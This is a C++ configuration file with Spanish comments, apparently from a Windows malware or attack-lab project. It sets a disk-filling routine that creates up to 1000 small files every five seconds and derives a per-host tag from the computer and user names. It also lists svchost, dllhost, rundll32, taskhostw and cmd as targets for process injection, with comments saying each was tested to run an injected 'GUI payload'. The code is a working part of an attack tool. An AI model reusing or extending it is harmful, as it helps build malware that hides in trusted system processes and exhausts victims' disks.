// src/Config.cpp
#include "../include/Config.h"
#include <windows.h>
#include <shlobj.h>
#include <cstdio>

// Relleno de disco
const int Config::MAX_FILES = 1000;
const int Config::FILE_SIZE_KB = 10;
const int Config::GENERATION_INTERVAL_MS = 5000;

// Modo de ejecución
bool Config::LabMode = false;
bool Config::ChildMode = false;
int Config::FillMB = 0;

const std::string& Config::InstanceTag() {
    static const std::string tag = [] {
        char computer[MAX_COMPUTERNAME_LENGTH + 1] = {0};
        DWORD csize = sizeof(computer);
        GetComputerNameA(computer, &csize);

        char user[256] = {0};
        DWORD usize = sizeof(user);
        GetUserNameA(user, &usize);

        // FNV-1a sobre equipo|usuario: estable en el host, distinto entre hosts.
        const std::string seed = std::string(computer) + "|" + user;
        unsigned int h = 2166136261u;
        for (unsigned char c : seed) {
            h ^= c;
            h *= 16777619u;
        }
        char buf[8] = {0};
        sprintf_s(buf, "%04x", h & 0xFFFFu);
        return std::string(buf);
    }();
    return tag;
}

std::string Config::Name(const std::string& base) {
    return base + "-" + InstanceTag();
}

std::vector<std::string> Config::GetTargetProcesses() {
    // Solo binarios que existen en un Windows 10/11 actual y que aceptan el
    // payload GUI. Verificado uno a uno: svchost, dllhost, rundll32, taskhostw
    // y cmd arrancan con la imagen inyectada; notepad falla con 0xC0000135 y
    // los antiguos write/mspaint/charmap ni siquiera existen en este build.
    return {
        "C:\\Windows\\System32\\svchost.exe",
        "C:\\Windows\\System32\\dllhost.exe",
        "C:\\Windows\\System32\\rundll32.exe",
        "C:\\Windows\\System32\\taskhostw.exe",
        "C:\\Windows\\System32\\cmd.exe"
    };
}
